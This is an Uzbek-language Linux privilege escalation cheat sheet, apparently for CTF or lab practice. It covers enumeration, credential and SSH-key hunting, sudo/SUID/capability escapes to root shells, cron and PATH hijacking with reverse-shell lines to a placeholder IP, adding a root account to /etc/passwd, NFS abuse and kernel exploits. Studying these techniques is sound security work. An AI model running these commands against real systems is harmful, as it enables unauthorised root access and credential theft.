# 🐧 Linux Privilege Escalation (Linux Imtiyoz Oshirish)

> **Maqsad:** Oddiy foydalanuvchidan root imtiyoziga ko'tarilish texnikalarini o'rganish.

---

## 📖 Privilege Escalation nima?

**Privilege Escalation (PrivEsc)** — past imtiyozli foydalanuvchidan yuqori imtiyozli (root) foydalanuvchiga o'tish.

```
www-data → user → sudo user → root
```

---

## 🔍 Enumeration (Ma'lumot Yig'ish)

### Tizim ma'lumoti:
```bash
hostname                    # Kompyuter nomi
uname -a                    # Kernel versiyasi
cat /proc/version           # Kernel versiyasi (batafsil)
cat /etc/os-release         # OS versiyasi
cat /etc/issue              # OS versiyasi
lscpu                       # CPU ma'lumoti
```

### Foydalanuvchilar:
```bash
whoami                      # Kim ekanligimiz
id                          # UID, GID, guruhlar
cat /etc/passwd             # Barcha foydalanuvchilar
cat /etc/shadow             # Parol hashlari (root kerak)
cat /etc/group              # Guruhlar
w                           # Tizimda kim bor
last                        # Oxirgi loginlar
```

### Tarmoq:
```bash
ifconfig                    # Tarmoq interfeyslari
ip addr                     # Tarmoq interfeyslari
netstat -tulpn              # Ochiq portlar
ss -tulpn                   # Ochiq portlar (yangi)
cat /etc/hosts              # Hosts fayl
route                       # Routing jadval
```

### Jarayonlar:
```bash
ps aux                      # Barcha jarayonlar
ps aux | grep root          # Root jarayonlar
top                         # Real vaqt jarayonlar
```

---

## 🛠️ Avtomatik Enumeration Vositalari

```bash
# LinPEAS (eng kuchli):
wget https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh

# LinEnum:
wget https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh
chmod +x LinEnum.sh
./LinEnum.sh

# linux-smart-enumeration:
wget https://raw.githubusercontent.com/diego-treitos/linux-smart-enumeration/master/lse.sh
chmod +x lse.sh
./lse.sh -l 1              # Daraja 1
./lse.sh -l 2              # Daraja 2 (batafsil)

# Meterpreter da:
run post/multi/recon/local_exploit_suggester
```

---

## 🎯 PrivEsc Texnikalari

### 1. Sudo (Eng Ko'p Ishlatiladigan)
```bash
# Sudo imtiyozlarini ko'rish:
sudo -l

# Natija misoli:
# (ALL) NOPASSWD: /usr/bin/find    ← find ni root sifatida
# (ALL) NOPASSWD: /usr/bin/vim
# (ALL) NOPASSWD: ALL              ← Hammasi!

# GTFOBins.github.io → Sudo bypass uchun
# Misol: find bilan root shell:
sudo find . -exec /bin/bash \; -quit

# vim bilan:
sudo vim -c ':!/bin/bash'

# python bilan:
sudo python3 -c 'import os; os.system("/bin/bash")'

# nmap bilan (eski versiya):
sudo nmap --interactive
nmap> !sh

# less bilan:
sudo less /etc/passwd
# less ichida: !bash
```

### 2. SUID Fayllar
```bash
# SUID fayllarni topish:
find / -perm -u=s -type f 2>/dev/null
find / -perm -4000 -type f 2>/dev/null

# Topilgan SUID fayllarni GTFOBins da tekshirish:
# https://gtfobins.github.io → SUID bo'limida

# Misol: bash SUID bo'lsa:
bash -p
# -p = privileged mode → root shell!

# find SUID bo'lsa:
find . -exec /bin/bash -p \; -quit

# cp SUID bo'lsa:
# /etc/passwd ni o'zgartirish:
openssl passwd -1 -salt hacker password123
# → $1$hacker$HASH
echo 'hacker:$1$hacker$HASH:0:0:root:/root:/bin/bash' >> /etc/passwd
su hacker
```

### 3. GUID Fayllar
```bash
# GUID fayllarni topish:
find / -perm -g=s -type f 2>/dev/null
find / -perm -2000 -type f 2>/dev/null
```

### 4. Capabilities (Imkoniyatlar)
```bash
# Capabilities tekshirish:
getcap -r / 2>/dev/null

# Misol natija:
# /usr/bin/python3.8 = cap_setuid+ep

# python3 cap_setuid bo'lsa:
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

# GTFOBins → Capabilities bo'limi
```

### 5. Cron Jobs (Vazifalar Jadvali)
```bash
# Cron joblarni ko'rish:
cat /etc/crontab
ls -la /etc/cron*
cat /var/spool/cron/crontabs/root

# Agar script root sifatida ishlasa va biz yoza olsak:
echo 'bash -i >& /dev/tcp/IP/4444 0>&1' > /path/to/script.sh
chmod +x /path/to/script.sh

# PATH manipulyatsiya:
# Agar crontab da: * * * * * backup.sh (to'liq yo'l yo'q)
export PATH=/tmp:$PATH
echo '#!/bin/bash' > /tmp/backup.sh
echo 'bash -i >& /dev/tcp/IP/4444 0>&1' >> /tmp/backup.sh
chmod +x /tmp/backup.sh
# Keyingi cron ishlaganda → root shell!
```

### 6. PATH Manipulyatsiya
```bash
# Agar SUID binary to'liq yo'lsiz buyruq chaqirsa:
strings /path/to/suid_binary    # Qaysi buyruqlar ishlatilgan?
# Misol: "service apache2 start" → service to'liq yo'lsiz

export PATH=/tmp:$PATH
echo '#!/bin/bash' > /tmp/service
echo '/bin/bash -p' >> /tmp/service
chmod +x /tmp/service
./suid_binary    # → root shell!
```

### 7. NFS (Network File System)
```bash
# NFS konfiguratsiya:
cat /etc/exports
# no_root_squash bo'lsa → zaiflik!

# Hujumchi tizimda:
showmount -e IP
mkdir /tmp/nfs
mount -t nfs IP:/share /tmp/nfs
cd /tmp/nfs
cp /bin/bash .
chmod +s bash    # SUID qo'yish
# Maqsad tizimda:
./bash -p        # → root shell!
```

### 8. Kernel Exploits
```bash
# Kernel versiyasi:
uname -r
# 3.13.0-24-generic

# searchsploit:
searchsploit linux kernel 3.13.0

# Mashhur kernel exploitlar:
# Dirty COW (CVE-2016-5195) → Linux 2.6.22 - 3.9
# Dirty Pipe (CVE-2022-0847) → Linux 5.8 - 5.16

# EXPLOIT ko'chirish va kompilatsiya:
gcc exploit.c -o exploit
./exploit
```

### 9. Parollar va Konfiguratsiya Fayllar
```bash
# Parollarni izlash:
grep -r "password" /etc/ 2>/dev/null
grep -r "passwd" /var/www/ 2>/dev/null
find / -name "*.conf" 2>/dev/null | xargs grep -l "password"
find / -name "*.php" 2>/dev/null | xargs grep -l "password"

# Tarix fayllar:
cat ~/.bash_history
cat ~/.mysql_history
cat ~/.nano_history

# SSH kalitlar:
find / -name "id_rsa" 2>/dev/null
find / -name "authorized_keys" 2>/dev/null

# Konfiguratsiya fayllar:
cat /etc/mysql/mysql.conf.d/mysqld.cnf
cat /var/www/html/config.php
cat /var/www/html/wp-config.php    # WordPress
```

### 10. Yozish Mumkin Bo'lgan /etc/passwd
```bash
# /etc/passwd ga yozish mumkinmi?
ls -la /etc/passwd

# Agar yozish mumkin bo'lsa:
openssl passwd -1 -salt hacker password123
echo 'hacker:$1$hacker$HASH:0:0:root:/root:/bin/bash' >> /etc/passwd
su hacker
```

---

## 🎯 Amaliy Misol: To'liq PrivEsc

```bash
# 1. Kim ekanligimiz:
whoami && id

# 2. Sudo tekshirish:
sudo -l

# 3. SUID topish:
find / -perm -4000 -type f 2>/dev/null

# 4. Cron jobs:
cat /etc/crontab

# 5. LinPEAS yuklash va ishlatish:
cd /tmp
wget http://HUJUMCHI_IP:8000/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh 2>/dev/null | tee linpeas_output.txt

# 6. GTFOBins da tekshirish → Exploit
# 7. Root shell → flag
cat /root/root.txt
```

---

## 💡 Eslab Qolish Uchun

| Texnika | Buyruq | Vosita |
|---------|--------|--------|
| **Sudo** | `sudo -l` | GTFOBins |
| **SUID** | `find / -perm -4000` | GTFOBins |
| **Cron** | `cat /etc/crontab` | Script o'zgartirish |
| **PATH** | `export PATH=/tmp:$PATH` | Soxta buyruq |
| **Kernel** | `uname -r` | searchsploit |
| **Parol** | `grep -r password /etc/` | — |

**Muhim saytlar:**
```
GTFOBins:  https://gtfobins.github.io    → sudo/SUID bypass
LinPEAS:   github.com/carlospolop/PEASS-ng
RevShells: https://revshells.com
```
